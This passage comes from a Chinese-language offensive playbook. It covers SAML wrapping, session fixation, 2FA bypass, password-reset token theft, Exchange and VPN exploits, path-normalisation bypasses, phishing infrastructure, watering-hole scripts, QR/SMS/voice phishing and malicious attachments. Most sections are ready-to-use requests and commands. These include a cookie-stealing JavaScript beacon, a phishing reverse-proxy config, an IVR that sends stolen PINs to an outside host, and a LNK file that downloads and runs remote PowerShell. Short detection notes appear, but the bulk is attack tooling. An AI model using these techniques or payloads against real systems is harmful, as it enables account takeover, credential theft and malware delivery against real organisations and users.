<Assertion ID="evil">...admin...</Assertion>
<Extensions><Assertion ID="orig"><ds:Signature>...</ds:Signature></Assertion></Extensions>

<!-- 4. 复制原断言：一份带签名一份不带，ID 互换 -->
<!-- 5. 用 <Object> 包裹原断言（签名内引用被挪到 Object） -->
<!-- 6. 用注释截断 ID 匹配：ID="orig" 与 ID="orig<!--x-->" -->
<!-- 7. 命名空间前缀混淆：<saml:Assertion> vs <Assertion xmlns="..."> 两份同名 -->
<!-- 8. 重复 ID：两份 ID="orig"，一份签名有效、一份内容被改（解析器取第一份验签、取最后一份用） -->
```

#### 25.2 Comment 截断（CVE-2017-11427 系）

```xml
<NameID>admin@target.tld<!--
-->.attacker.tld</NameID>
<!-- 有的解析器取 "admin@target.tld"，有的取拼接后的完整串 → 用户名比对错位 -->
```

#### 25.3 证书混淆

```xml
<!-- 自签证书替换 -->
<ds:X509Certificate>MII...attacker cert...</ds:X509Certificate>
<!-- 同一响应里放两个 KeyInfo，验签取第一个、业务取第二个 -->
<!-- 用 RSA 公钥当 HMAC 密钥（同 JWT 的 RS→HS 思路，SAML 里体现为签名算法改写） -->
<ds:SignatureMethod Algorithm="http://www.w3.org/2000/09/xmldsig#hmac-sha1"/>
```

#### 25.4 SAML Raider 流程

```text
Burp → SAML Raider → 拦截 SAMLResponse
1) "Certs" 面板导入目标证书
2) 右键 → "Send Certificate" / "Wrap Message"（自动生成 XSW1~XSW8）
3) 逐个发送，观察是否以 admin 身份登录
4) "Edit" 面板把 NameID 改成 admin@target.tld、改 AttributeValue 里的 role=admin
5) 去掉 <Conditions NotOnOrAfter> 与 <SubjectConfirmationData NotOnOrAfter> 做重放
```

**成功标志**：登录后身份是 `admin@target.tld`；同一 SAMLResponse 用两次都成功（未防重放）；`NotOnOrAfter` 已过期仍被接受。

**日志特征**：`SAMLResponse` 解码后含多个 `<Assertion>`；`ID` 重复；`Signature` 位置不在第一个 `Assertion` 内；`NotBefore`/`NotOnOrAfter` 窗口异常宽或缺失。

---

### 26. 会话固定与会话劫持

**原理**：固定 = 服务端在登录前后**不换** session id，攻击者预先把自己的 id 塞给受害者，受害者登录后该 id 变成已认证；劫持 = 已认证 id 被第三方拿到（日志、Referer、URL、XSS、子域 cookie 覆盖）。

#### 26.1 会话固定

```bash
# 1) 未登录拿一个 session
curl -s -D- -o /dev/null https://target.tld/ | grep -i set-cookie
# 2) 用这个 id 完成登录
curl -s -c jar.txt -b 'SESSIONID=ATTACKER_KNOWN' -X POST https://target.tld/login \
  -d 'user=victim&pass=victim' -o /dev/null -w '%{http_code}\n'
# 3) 登录后用同一 id 访问（成功 = 未 regenerate）
curl -s -b 'SESSIONID=ATTACKER_KNOWN' https://target.tld/api/me | head -c 200
```

变体：`?jsessionid=ATTACKER_KNOWN`（URL 重写）；`;jsessionid=`；`Set-Cookie: SESSIONID=...; domain=.target.tld`（子域可覆写）；`__Host-` 缺失。

#### 26.2 劫持面

```text
1. Cookie 缺 HttpOnly → XSS 直接读
2. Cookie 缺 Secure → http 明文链路泄露
3. Cookie 缺 SameSite → CSRF 配合
4. domain=.target.tld → 任意子域（含被接管的子域）可写
5. session id 出现在 URL / Referer → 第三方统计、外链泄露
6. 无 User-Agent / IP 绑定 → 拿到即可用
7. 登出只清客户端 Cookie，服务端 session 仍有效（token 复用）
```

```bash
# 登出后复用旧 cookie
curl -s -b 'SESSIONID=OLD' -c jar.txt -X POST https://target.tld/logout -o /dev/null
curl -s -b 'SESSIONID=OLD' https://target.tld/api/me -w '\n%{http_code}\n' | tail -2
```

**成功标志**：登录后 `Set-Cookie` 未出现（id 未换）；登出后旧 id 仍 200；子域能覆写父域 cookie。

**日志特征**：同一 session id 出现在两个不同 IP/UA；登录成功事件与 session 创建事件不是同一条；`Referer` 里含 `jsessionid=`。

---

### 27. 2FA 绕过

**原理**：2FA 的校验结果以"响应字段 / 会话标记 / 后续请求是否放行"三种形式体现，任一处可篡改或跳过就是绕过；OTP 本身还可被爆破、重放、并发复用。

#### 27.1 响应篡改

```http
POST /api/login/verify HTTP/1.1
Host: target.tld
Content-Type: application/json

{"user":"victim","otp":"000000"}
→ 响应 {"success":false,"mfa_required":true,"token":null}
改成本地替换（Burp Match&Replace / 代理脚本）：
   "success":true
   "mfa_required":false
   "verified":1
```
```bash
# 直接跳过第二步，拿第一步的临时 token 打业务接口
curl -s -H 'Authorization: Bearer <step1_temp_token>' https://target.tld/api/me
# 把 mfa 标记塞进请求（有的实现信任客户端）
curl -s -X POST https://target.tld/api/me -H 'Cookie: session=XXX' -d 'mfa=true'
```

#### 27.2 备份码爆破

```bash
# 8 位数字、无速率限制 → 直接 ffuf
ffuf -u https://target.tld/api/login/verify -X POST -H 'Content-Type: application/json' \
  -H 'Cookie: session=XXX' -d '{"otp":"FUZZ"}' -w <(seq -w 000000 999999) \
  -fr 'invalid' -t 50 -mc 200
# 备份码（10 个 8 位字母数字）批量试
ffuf -u https://target.tld/api/login/backup -X POST -d '{"code":"FUZZ"}' \
  -w backupcodes.txt -fr 'invalid'
```

#### 27.3 OTP 重用 / 竞态

```python
# 同一 OTP 并发用 20 次（一次有效码开 20 个会话）
# 复用 14 章 singlepacket.py，body 换成 {"otp":"123456"}
# 或用 aiohttp 单连接并发
```

#### 27.4 中间人钓鱼（Evilginx 类）

```text
1. 反向代理真站登录页，受害者看到真证书（子域/相似域）
2. 受害者输入密码 → 代理转发真站
3. 真站要求 OTP → 代理把页面透传给受害者 → 受害者输入 → 代理转发
4. 代理拿到真站下发的 session cookie（含已通过 2FA 的会话）
5. 关键：代理需放行 /ws、/api/push（推送式 2FA）、加 Cookie 的 domain 重写
nginx 侧最小配置：
  proxy_pass https://real.target.tld;
  proxy_set_header Host real.target.tld;
  proxy_cookie_domain real.target.tld evil.tld;
  proxy_ssl_server_name on;
```

**成功标志**：不输 OTP 直接进业务页；`ffuf` 命中一个码；同一 OTP 建立多个会话；钓鱼代理拿到 `session` 后可在自己浏览器直接登录。

**日志特征**：`/login` 成功后无 `/verify` 调用；同一账号 OTP 尝试次数上百；同一 OTP 两次成功；登录来源 IP 与后续请求 IP 不同。

---

### 28. 密码重置链

**原理**：重置流程把"身份证明"外包给一个链接/token，安全全压在 token 的**不可预测 + 绑定用户 + 一次性 + 短时效**四点上；链接里的 host 若取自请求头，还能把 token 送到攻击者域。

#### 28.1 Host 头注入偷 token

```http
POST /api/password/forgot HTTP/1.1
Host: target.tld
X-Forwarded-Host: evil.tld
X-Forwarded-Server: evil.tld
X-Host: evil.tld
Content-Type: application/json

{"email":"victim@target.tld"}
→ 邮件里链接变成 https://evil.tld/reset?token=...
```
变体：`Host: evil.tld`（直改）、`Host: target.tld:443@evil.tld`、`X-Forwarded-Host: target.tld, evil.tld`（多值取第一个/最后一个）、`Forwarded: host=evil.tld`、`X-Original-URL`。

#### 28.2 token 可预测

```bash
# 时间戳型：同一秒注册两个账号，比对 token 差异
for i in 1 2 3; do
  curl -s -X POST https://target.tld/api/password/forgot -d 'email=victim@x.tld' -o /dev/null
  sleep 1
done
# 邮箱/用户名派生型：md5(email)、base64(email)、crc32
python3 -c "import hashlib;print(hashlib.md5(b'victim@x.tld').hexdigest())"
# 递增/自增 ID 型：连发两次看是否只差 1
```

#### 28.3 token 不过期 / 可复用 / 跨用户

```bash
# 1) 用一次后复用
curl -s -X POST https://target.tld/api/password/reset -d 'token=T&password=New1' -w '%{http_code}\n'
curl -s -X POST https://target.tld/api/password/reset -d 'token=T&password=New2' -w '%{http_code}\n'
# 2) 换邮箱不换 token（token 与用户未绑定）
curl -s -X POST https://target.tld/api/password/reset -d 'token=VICTIM_T&email=me@x.tld&password=New1'
# 3) 过期后仍可用（改客户端时间/直接等 2 小时再试）
# 4) token 在响应体/JS 里回显
curl -s -X POST https://target.tld/api/password/forgot -d 'email=me@x.tld' | grep -i token
```

#### 28.4 完整接管链

```text
1. 枚举有效邮箱（/forgot 的响应长度/时间差异）
2. 触发 victim@target.tld 的重置，同时用 X-Forwarded-Host: evil.tld 把链接打到自己的邮件服务器
3. 从邮件取 token（或从 Referer 泄露里取）
4. POST /reset 改密码
5. 用新密码登录 → 若有 2FA，回 27 章
```

**成功标志**：邮件里的链接域是 `evil.tld`；同一 token 第二次仍 200；改 `email` 参数后目标账号密码被改。

**WAF 绕过**：`X-Forwarded-Host` 拆成 `X-Forwarded-Host: evil.tld` + `X-Forwarded-Host: target.tld` 双头；用 `X-Forwarded-Port` 构造 `target.tld:evil.tld`；用 IDN 同形域。

**日志特征**：`/forgot` 请求带 `X-Forwarded-Host`/`X-Host` 且值与 `Host` 不同；同一 token 两次 `/reset`；`/reset` 参数含 `email` 且与会话用户不符。

---

## 七、边界与基础设施

### 29. Exchange：autodiscover / EWS / OWA 攻击面

**原理**：Exchange 把认证面分散在 `/autodiscover`、`/ews`、`/owa`、`/mapi`、`/powershell`、`/ecp` 六个虚拟目录，前端（Client Access）与后端（Mailbox）版本不同就产生认证绕过。ProxyLogon 系在**前端反序列化/路径规范化**，ProxyShell 系在**后端路径重写 + 邮箱接管**。

#### 29.1 面枚举

```bash
B=https://mail.target.tld
for p in /owa/ /ecp/ /ews/exchange.asmx /autodiscover/autodiscover.xml /mapi/ /powershell/ \
         /rpc/rpcproxy.dll /owa/auth/logon.aspx /ecp/Current/exporttool/microsoft.exchange.ediscovery.exporttool.application; do
  curl -sk -o /dev/null -w "%{http_code} $p\n" "$B$p"
done
# 版本指纹：/owa/ 的 X-OWA-Version、/ecp/ 的 X-FEServer、/ews/ 的 X-DiagInfo
curl -sk -D- -o /dev/null "$B/owa/" | grep -iE 'x-owa-version|x-feserver|x-diaginfo|x-calculatedbetarget'
```

#### 29.2 ProxyLogon（CVE-2021-26855 SSRF + 26857 反序列化 + 27065 webshell）

```http
POST /ecp/picker.ashx HTTP/1.1
Host: mail.target.tld
Cookie: X-BEResource=mail.target.tld/ecp/DDI/DDIService.svc/GetObject?schema=XY&msExchEcpCanary=<canary>; 
Content-Type: application/x-www-form-urlencoded
Content-Length: 0
```
要点：`X-BEResource` 里的主机名用 `localhost` 或 `127.0.0.1` 走内网；`msExchEcpCanary` 需先通过 `/ecp/DDI/DDIService.svc/SetObject?schema=Logon&msExchEcpCanary=` 拿有效 canary。
检测/利用的稳定判据：`/ecp/picker.ashx` 返回 200 且响应含 `Canary` 字段的 XML；带错误 `X-BEResource` 值时返回 `Negotiate security package` 报文。

#### 29.3 ProxyShell（CVE-2021-34473 + 34523 + 31207）

```text
1) 绕过前端认证：/autodiscover/autodiscover.json?@target.tld/owa/&Email=autodiscover/autodiscover.json%3f@target.tld
   → 用 34473 的路径混淆拿到后端访问权
2) 拿用户 SID：POST /autodiscover/autodiscover.json?@target.tld/mapi/emsmdb/?MailboxId=<sid>@target.tld
3) 写文件：/powershell 需先用 34523 拿 X-Rps-CAT 令牌
   POST /powershell/ HTTP/1.1
   X-Rps-CAT: <base64 token>
   ...
4) 落 webshell 到 /owa/auth/<random>.aspx 或 /aspnet_client/
```

#### 29.4 检测（防守视角可用来自检）

```bash
# 日志里搜 34473/26855 的特征
grep -E 'autodiscover\.json\?.*@' *.log | head
grep -E 'X-BEResource|X-Rps-CAT|X-AnchorMailbox' *.log | head
grep -E '/owa/auth/[a-z0-9]{8,}\.aspx' *.log | head
grep -E 'SetObject\?schema=Logon' *.log | head
```

**成功标志**：`/ecp/picker.ashx` 返回 200 且非登录页；`/powershell/` 返回 cmdlet 输出；`/owa/auth/xxx.aspx` 可访问且执行。

**日志特征**：IIS 日志出现 `X-BEResource`/`X-Rps-CAT`/`X-AnchorMailbox`；`/autodiscover/autodiscover.json` 带 `@` 与 URL 编码 `%3f`；`/owa/auth/` 下新增 `.aspx`；`/mapi/emsmdb` 带外部 `MailboxId`。

---

### 30. VPN / 边界设备

**原理**：边界设备把"认证前可访问的接口"暴露得比想象中多（登录页、门户、书签、ICA、pre-auth 检查接口），CVE 大多落在这层；利用前先确认版本与"是否启用该功能"。

| 设备 | CVE | 前置条件 | 关键请求 | 判据 |
| --- | --- | --- | --- | --- |
| Citrix NetScaler / ADC | CVE-2023-4966 (CitrixBleed) | Gateway/AAA 启用，`/oauth/idp/.well-known/openid-configuration` 可达 | `GET /oauth/idp/.well-known/openid-configuration HTTP/1.1` + `Host: <长串>`，响应头里溢出泄露内存（含 session cookie） | 响应 `Set-Cookie: NSC_AAAC=` 长度异常（>9KB）或响应体含内存片段 |
| Citrix ADC | CVE-2019-19781 | 存在 `/vpn/../vpns/` 路径穿越 | `POST /vpn/../vpns/portal/scripts/newbm.pl` 写 XML → `GET /vpn/../vpns/portal/<name>.xml` 执行 | 写文件返回 200；`<name>.xml` 返回 `id` 输出 |
| Pulse Secure (Ivanti) | CVE-2019-11510 | 任意文件读 | `GET /dana-na/../dana/html5acc/guacamole/../../../../../../../etc/passwd?/dana/html5acc/guacamole/` | 返回 passwd；进一步读 `/data/runtime/mtmp/system` 拿明文凭据 |
| Pulse Secure | CVE-2021-22893 | 认证前 RCE | `/dana-na/auth/url_default/welcome.cgi` 利用链 | 落地文件可访问 |
| Fortinet FortiGate SSL-VPN | CVE-2018-13379 | 路径穿越读 session 文件 | `GET /remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession` | 返回含 `var fgt_lang` 的明文（用户名/密码） |
| Fortinet FortiOS | CVE-2022-42475 | 管理接口暴露 | 构造 `cli` 请求触发堆溢出，落 `nodefgt` 文件 | 见公开 PoC 的偏移 |
| F5 BIG-IP | CVE-2023-46747 | TMUI 暴露（:443/mgmt/tmui） | `POST /mgmt/tm/util/bash` 带 `X-F5-Auth-Token` 绕过（AJP 请求走私前缀） | 返回 `commandResult` 含 `id` 输出 |
| F5 BIG-IP | CVE-2020-5902 | TMUI 暴露 | `GET /tmui/login.jsp/..;/tmui/locallb/workspace/tmshCmd.jsp?command=list+auth+user` | 返回 XML 含用户列表 |
| F5 BIG-IP | CVE-2022-1388 | `/mgmt/shared/authn/login` 可达 | `POST /mgmt/shared/authn/login` + `X-F5-Auth-Token: a` + `Connection: X-F5-Auth-Token` | 返回 200 token |
| GlobalProtect (PAN-OS) | CVE-2024-3400 | GlobalProtect 网关启用 | `POST /ssl-vpn/hipreport.esp` + `Cookie: SESSID=/../../../var/appweb/sslvpndocs/global-protect/portal/images/<x>.txt` | 文件落地可访问 |
| SonicWall | CVE-2024-40766 | SSL-VPN 暴露 | `/cgi-bin/sslvpnclient` 未授权访问 + SQL 注入 | 返回 200 非登录页 |
| Cisco ASA | CVE-2020-3187 | WebVPN 启用 | `GET /+CSCOE+/session_password.html` 未授权 | 200 |

#### 30.1 批量指纹（不改动目标状态）

```bash
B=https://vpn.target.tld
curl -sk -o /dev/null -w '%{http_code} ' "$B/vpn/../vpns/portal/scripts/newbm.pl"
curl -sk -o /dev/null -w '%{http_code} ' "$B/dana-na/auth/url_default/welcome.cgi"
curl -sk -o /dev/null -w '%{http_code} ' "$B/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession"
curl -sk -o /dev/null -w '%{http_code} ' "$B/tmui/login.jsp/..;/tmui/locallib/workspace/tmshCmd.jsp?command=list+auth+user"
curl -sk -o /dev/null -w '%{http_code} ' "$B/global-protect/login.esp"
curl -sk -o /dev/null -w '%{http_code}\n' "$B/+CSCOE+/logon.html"
```

**成功标志**：FortiGate 那条返回 `var fgt_lang` 开头明文；F5 的 `tmshCmd.jsp` 返回 `<response><commandResult>`；CitrixBleed 的 `Set-Cookie` 超长。

**日志特征**：路径含 `..;/`、`/vpn/../`、`/../../../..`；`lang=` 参数含 `/`；`/mgmt/tm/util/bash` 被外部 IP 访问；同一 IP 短时间内枚举多产品路径。

---

### 31. 负载均衡 / 反向代理

**原理**：`X-Forwarded-*` 家族只有在"边缘追加、应用取第一个"时安全；若应用取最后一个或直接信任客户端给的值，就能改协议、改 host、改 IP，绕过基于 scheme/IP 的 ACL。
HAProxy 的 ACL 匹配发生在**规范化之前**，路径穿越与编码差异能骗过 `path_beg` 规则。

#### 31.1 X-Forwarded-* 信任链污染

```http
GET /admin HTTP/1.1
Host: target.tld
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: localhost
X-Forwarded-Proto: https
X-Forwarded-Port: 443
X-Real-IP: 127.0.0.1
X-Client-IP: 127.0.0.1
X-Originating-IP: 127.0.0.1
Forwarded: for=127.0.0.1;host=localhost;proto=https
True-Client-IP: 127.0.0.1
CF-Connecting-IP: 127.0.0.1
Cluster-Client-IP: 127.0.0.1
```

取哪个值决定成败：
```bash
# 逐个位置试探（前端追加在末尾，应用若取首个=客户端可控）
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/admin -H 'X-Forwarded-For: 127.0.0.1'
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/admin -H 'X-Forwarded-For: 1.2.3.4, 127.0.0.1'
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/admin -H 'X-Forwarded-For: 127.0.0.1, 1.2.3.4'
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/admin -H 'X-Forwarded-Proto: https'   # 强制绕 http->https 跳转
curl -s -o /dev/null -w '%{http_code}\n' https://target.tld/admin -H 'X-Forwarded-Prefix: /admin'
```

#### 31.2 HAProxy ACL 绕过

```
# 经典：path_beg /admin 被穿越绕过
/admin/../public/x            → 规范化后是 /public/x，但 ACL 匹配前是 /admin/...
/./admin/x
//admin/x
/%2fadmin/x
/admin%2f..%2fadmin/x
/admin/..;/admin/x
/admin/x?=y
/admin/x#=y
/x/../admin/x
```

```bash
# 用 --path-as-is 保留原始路径，不让 curl 规范化
curl -s --path-as-is -o /dev/null -w '%{http_code}\n' 'https://target.tld/admin/../public/index.html'
curl -s --path-as-is -o /dev/null -w '%{http_code}\n' 'https://target.tld/..;/admin'
curl -s --path-as-is -o /dev/null -w '%{http_code}\n' 'https://target.tld/%2e%2e/admin'
```

#### 31.3 ACL 判定顺序差异

```text
场景：haproxy 规则
  acl is_admin path_beg /admin
  acl is_static path_end .css
  use_backend admin if is_admin
  use_backend static if is_static
打 /admin/x.css → 命中 is_static（后端是静态服务，但路径是 admin）
打 /admin/../static/x → is_admin 先命中，转发到 admin 后端，admin 后端再穿越到 static
```

**成功标志**：带 `X-Forwarded-Proto: https` 后 http→https 跳转消失；`X-Forwarded-For: 127.0.0.1` 让 `/admin` 从 403 变 200；`--path-as-is` 的穿越路径返回 200 而规范化路径返回 404。

**日志特征**：同一请求在 LB 与源站日志里路径不同（LB 记 `%2e`，源站记 `..`）；`X-Forwarded-For` 含多个 IP；`X-Forwarded-Proto: https` 但实际是 http 端口。

---

### 32. K8s Ingress / API Gateway 路径规范化

**原理**：Ingress Controller（nginx-ingress、Traefik、ALB、APISIX）各自做路径规范化与匹配，且**匹配发生在规范化之后或之前各不相同**；后端应用再做一次规范化。两次规范化不一致 = 鉴权绕过。

#### 32.1 五个差异点

```text
1. use-regex / rewrite-target 的顺序：先匹配后重写 vs 先重写后匹配
2. nginx 的 merge_slashes on/off：//api//admin 合并与否
3. Traefik 的 Path vs PathPrefix 与大小写敏感性
4. ALB 的 path pattern 是精确/前缀/通配，且不做 *.ext 特殊处理
5. APISIX/Kong 的 route uri 支持 /* 与 ** 语义不同
```

```bash
# 逐个打（K8s nginx-ingress 常见配置下）
B=https://target.tld
for p in '/api/admin' '//api/admin' '/api//admin' '/api/./admin' '/api/%2e/admin' \
         '/api/admin/../admin' '/API/admin' '/api/admin%00' '/api/admin;' '/api/%61dmin' \
         '/api/admin/' '/api/admin.json' '/api/secrets/../admin'; do
  curl -s --path-as-is -o /dev/null -w "%{http_code} $p\n" "$B$p"
done
```

#### 32.2 rewrite-target 的吞噬

```yaml
# 危险配置：捕获组被后续路径吃掉
annotations:
  nginx.ingress.kubernetes.io/rewrite-target: /$2
  nginx.ingress.kubernetes.io/use-regex: "true"
spec:
  rules:
  - http:
      paths:
      - path: /api(/|$)(.*)
        backend: {serviceName: internal-api, servicePort: 80}
```
打点：`/api/admin` 被重写成 `/admin` 命中后端；`/api/..%2fadmin` 让 `$2` 带上穿越；`/api/(.*)` 匹配到 `/api/x/y` 时后端看到 `/x/y`。

#### 32.3 常见网关的绕过表

| 网关 | 绕过串 | 效果 |
| --- | --- | --- |
| nginx-ingress | `/api/..%2fadmin` | 前端不规范化，后端解码后穿越 |
| nginx-ingress | `//api/admin`（`merge_slashes off`） | ACL 按 `/api` 前缀不匹配，路由仍到后端 |
| Traefik | `/api/%2e%2e/admin` | `PathPrefix` 按原始串匹配 |
| AWS ALB | `/api/admin%2f..%2fadmin` | ALB 不规范化 `%2f` |
| APISIX | `/api/admin/./` | 路由 `/*` 匹配后仍转发原路径 |
| Kong | `/api/admin%00.json` | 正则 route 匹配到，后端截断 |
| Envoy | `/api/admin\x20` | header 值尾空格保留 |
| Istio | `/api/admin;` | 矩阵参数前缀匹配 |

**成功标志**：`--path-as-is` 的变形路径返回 200 而 `//api/admin` 返回 403；后端日志路径是 `/admin` 但网关日志是 `/api/admin`；同一资源两种写法鉴权结果不同。

**日志特征**：网关日志与后端日志路径不一致；路径含 `%2e`/`%2f`/`;`/`%00`；`//` 连续斜杠；同一 IP 枚举路径变体。

---

## 八、社工投递（技术侧）

### 33. 钓鱼基础设施

**原理**：邮件到达率由三件事决定——域名/IP 的**历史信誉**、**SPF/DKIM/DMARC** 的配置一致性、**发送节奏**（预热）。技术侧要做的就是把这三项做成"看起来像正常发信方"。

#### 33.1 域名与 DNS

```bash
# 域名年龄（<30 天在多家网关里直接降权）
whois target-lure.tld | grep -iE 'creation|created|registrar'
# 信誉
curl -s "https://check.spamhaus.org/results?q=target-lure.tld"
# 反向解析与 PTR
dig +short -x $(dig +short A mail.target-lure.tld)
dig +short TXT target-lure.tld
dig +short TXT _dmarc.target-lure.tld
dig +short TXT default._domainkey.target-lure.tld
```

#### 33.2 SPF / DKIM / DMARC 最小正确配置

```dns
; SPF：只列自己发信的 IP，-all 硬失败
target-lure.tld.        TXT  "v=spf1 ip4:203.0.113.10 ip4:203.0.113.11 include:_spf.google.com -all"

; DMARC：先 p=none 观察，再 p=reject，rua 指向自己能收的信箱
_dmarc.target-lure.tld. TXT  "v=DMARC1; p=reject; sp=reject; adkim=s; aspf=s; pct=100; rua=mailto:dmarc@target-lure.tld"

; DKIM：2048 位，selector 用 default / s1 / google
default._domainkey.target-lure.tld. TXT "v=DKIM1; k=rsa; p=MIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A..."
```

```bash
# 生成 DKIM 密钥对
openssl genrsa -out dkim.key 2048
openssl rsa -in dkim.key -pubout -out dkim.pub
# 把 dkim.pub 去掉头尾换行拼成一行填进 TXT
```

#### 33.3 发信 IP 预热节奏（新 /24）

```text
Day 1-3   : 50 封/天，全部发给高互动收件人（自己列表里的活跃地址）
Day 4-7   : 200 封/天，混入 10% 冷地址
Day 8-14  : 1000 封/天，监控 bounce <2%、complaint <0.1%
Day 15-21 : 5000 封/天
Day 22+   : 全量
每档都要看：SPF/DKIM 通过率 100%、DMARC alignment、Google Postmaster 的 reputation
```

#### 33.4 发信侧对齐（避免被 DMARC 打回）

```text
1. MAIL FROM 域 与 From: 头域对齐（SPF alignment）
2. DKIM d= 域 与 From: 域对齐（DKIM alignment）
3. Return-Path 不要跨域
4. 不要用裸 IP 发信
5. 每封信带 List-Unsubscribe（批量类）
6. 连接用 TLS + 正确的 HELO（等于 PTR 记录）
```

**成功标志**：`dig` 三条 TXT 都返回；Gmail 里"显示原始邮件"看到 `spf=pass dkim=pass dmarc=pass`；Postmaster 域信誉从 Low 升到 Medium/High。

**日志特征**（防守视角）：新注册域 + SPF `-all` + DKIM 2048 + DMARC `p=reject` 的"配置过于标准"组合本身是特征；PTR 与 HELO 一致但域名年龄 <7 天。

---

### 34. 水坑：第三方脚本供应链

**原理**：目标行业从业者每天必开的站点（行业协会、招标平台、招聘站、统计站、CDN 上的公共库）加载的第三方 JS，是进入内网成本最低的通道。选点看三件事：脚本是否被内网白名单、脚本宿主是否可被接管、页面是否被高频访问。

#### 34.1 选点与侦察

```bash
# 1) 抓目标行业 Top 站的第三方脚本
curl -s https://industry-site.tld/ | grep -oE '<script[^>]+src="[^"]+"' | sort -u
# 2) 找被引用的公共库与其版本
curl -s https://industry-site.tld/ | grep -oE 'cdn[^"]+\.js' | sort -u
# 3) 检查 SRI 是否缺失（缺 = 可篡改）
curl -s https://industry-site.tld/ | grep -c 'integrity='
# 4) 查接管面：过期域名、可注册的 npm 包名、S3 bucket 名
whois third-party-cdn.tld | grep -iE 'expir|status'
```

#### 34.2 三种接管路径

```text
1. 过期域名接管：站点引用的 analytics.oldvendor.tld 域名已过期 → 注册 → 放同样的 JS 路径
2. S3/OSS bucket 接管：脚本 src 指向 https://vendor-assets.s3.amazonaws.com/x.js，bucket 已释放 → 抢占 bucket 名
3. npm 依赖投毒：站点用 bundler 且依赖未锁版本 → 发布同名高版本包 → CI 构建时拉入
```

```bash
# S3 bucket 抢占检测（只读判断）
curl -s -o /dev/null -w '%{http_code}\n' https://vendor-assets.s3.amazonaws.com/
# 404 + "NoSuchBucket" = 可抢占；403 = 存在但私有
curl -s https://vendor-assets.s3.amazonaws.com/ | head -3

# npm 包名可注册判断
npm view <package-name> versions --json 2>&1 | head -5
```

#### 34.3 载荷形态（要"看起来像统计代码"）

```javascript
// 伪装成统计脚本：延迟执行 + 只对目标行业域名生效 + 静默
(function(){
  var ok = /\.(gov|edu|corp-target)\./.test(location.hostname) || document.referrer.indexOf('target') > -1;
  if(!ok) return;
  setTimeout(function(){
    var i = new Image();
    i.src = 'https://collect.target-lure.tld/p?u=' + encodeURIComponent(location.href)
          + '&c=' + encodeURIComponent(document.cookie);
  }, 5000 + Math.random()*5000);
})();
```

**成功标志**：`integrity=` 计数为 0；过期域名可注册；bucket 返回 `NoSuchBucket`；目标行业站点页面加载了可控路径的 JS。

**日志特征**（防守视角）：页面请求了非白名单 JS 域；同一 JS 文件内容哈希变化但 URL 不变；JS 里有 `document.cookie` + `new Image()` 组合；出站请求指向新注册域。

---

### 35. 二维码 / 短信 / 语音钓鱼技术要点

**原理**：二维码把 URL 从"可被邮件网关扫描的文本"变成"图像"，绕过基于 URL 提取的检测；短信/语音走电信侧，绕开企业邮件网关。技术要点集中在**落地页的移动端适配**与**短链/跳转链的存活**。

#### 35.1 二维码

```bash
# 生成（带 logo、可纠错）
qrencode -o qr.png -s 10 -m 4 -l H "https://t.target-lure.tld/qr?id=A1B2"
# 解码验证（确保扫出来是你要的串）
zbarimg -q qr.png
# 长链压缩：先用跳转链缩短，二维码只放短链，后端随时换落地页
```

要点：
```text
1. 纠错级别 H（30%）允许中间叠 logo
2. 落地页做 UA 分流：移动端出钓鱼页，桌面端出正常官网（躲避人工核查）
3. 二维码指向的域名要短、要像内部系统（sso-<corp>.tld）
4. 打印物料里嵌二维码时不要用纯黑，用深灰（部分扫描器对纯黑反而不敏感）
```

#### 35.2 短信

```text
1. 通道：企业短信网关（需报备签名）→ 用"通知类"模板过审，正文里放短链
2. 发送号码伪装：用 alphanumeric sender ID（多数运营商不校验）
3. 落地页必须 <100KB、首屏 <1s，否则移动端跳出
4. 短链域要做 HTTPS + 有效证书（http 短链在 iOS 上会被警告）
```

```bash
# 短链跳转（nginx，按 UA/时间切换落地页）
location /s {
  if ($http_user_agent ~* "bot|crawler|spider") { return 302 https://real-site.tld; }
  return 302 https://landing.target-lure.tld/l?c=$arg_c;
}
```

#### 35.3 语音（vishing）技术侧

```text
1. IVR 仿冒：用 Asterisk/FreeSWITCH 搭"请输入工号/密码"的 IVR，录音留证
2. 来电显示伪造：SIP 里 From 头 + 运营商线路的 CLI 透传（需线路支持）
3. 双向录音与转接：把"验证"环节转给真人，提高完成率
4. 号码池轮换：每个号码打 N 通就换，避免被标记
```

```ini
; Asterisk 最小 IVR（extensions.conf）
[ivr]
exten => s,1,Answer()
 same => n,Playback(welcome)
 same => n,Read(PIN,,4,,2,5)
 same => n,Set(CURL_RESULT=${CURL(http://collect.target-lure.tld/p?pin=${PIN})})
 same => n,Playback(thanks)
 same => n,Hangup()
```

**成功标志**：`zbarimg` 解出的 URL 与预期一致；短链在 iOS/Android 都正常跳转；短信到达率 >90%；IVR 收到回传的 PIN。

**日志特征**（防守视角）：短链域证书签发 <7 天；二维码图片在邮件附件里且 URL 不可提取；同一短链域被大量不同号码访问；来访 UA 全是移动端且无 Referer。

---

### 36. 附件免杀构造要点

**原理**：邮件网关对"可执行文件"拦得严，对**容器格式**（ISO/IMG/VHD）、**快捷方式**（LNK）、**笔记格式**（OneNote）、**纯 HTML**（HTML smuggling）拦得松。核心是把 payload 藏进网关不解包/不解析的层里。

#### 36.1 LNK

```powershell
# 生成指向 powershell 的 LNK（TargetPath 塞满 260 字符绕过长路径校验）
$s = (New-Object -ComObject WScript.Shell).CreateShortcut("$env:USERPROFILE\Desktop\invoice.lnk")
$s.TargetPath = "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe"
$s.Arguments  = "-nop -w hidden -c `"IEX(New-Object Net.WebClient).DownloadString('https://t.target-lure.tld/a')`""
$s.IconLocation = "$env:SystemRoot\System32\shell32.dll,1"
$s.WindowStyle = 7
$s.Save()
```
要点：图标用系统图标；`TargetPath` 里塞空格填充到 260 字符边界让 EDR 的路径解析截断；`Arguments` 里用 `IEX` + 远程拉取，LNK 本体不含 payload。

#### 36.2 ISO / IMG

```bash
# Linux 侧生成 ISO（带 Autorun 与 lnk）
mkdir -p iso/ && cp invoice.lnk iso/ && cp readme.txt iso/
genisoimage -o invoice.iso -J -R -V "INVOICE" iso/
# 关键：ISO 内放 .lnk + 一个正常 PDF 做掩护；Windows 挂载 ISO 后不标 Mark-of-the-Web 的旧版本会直接执行
```

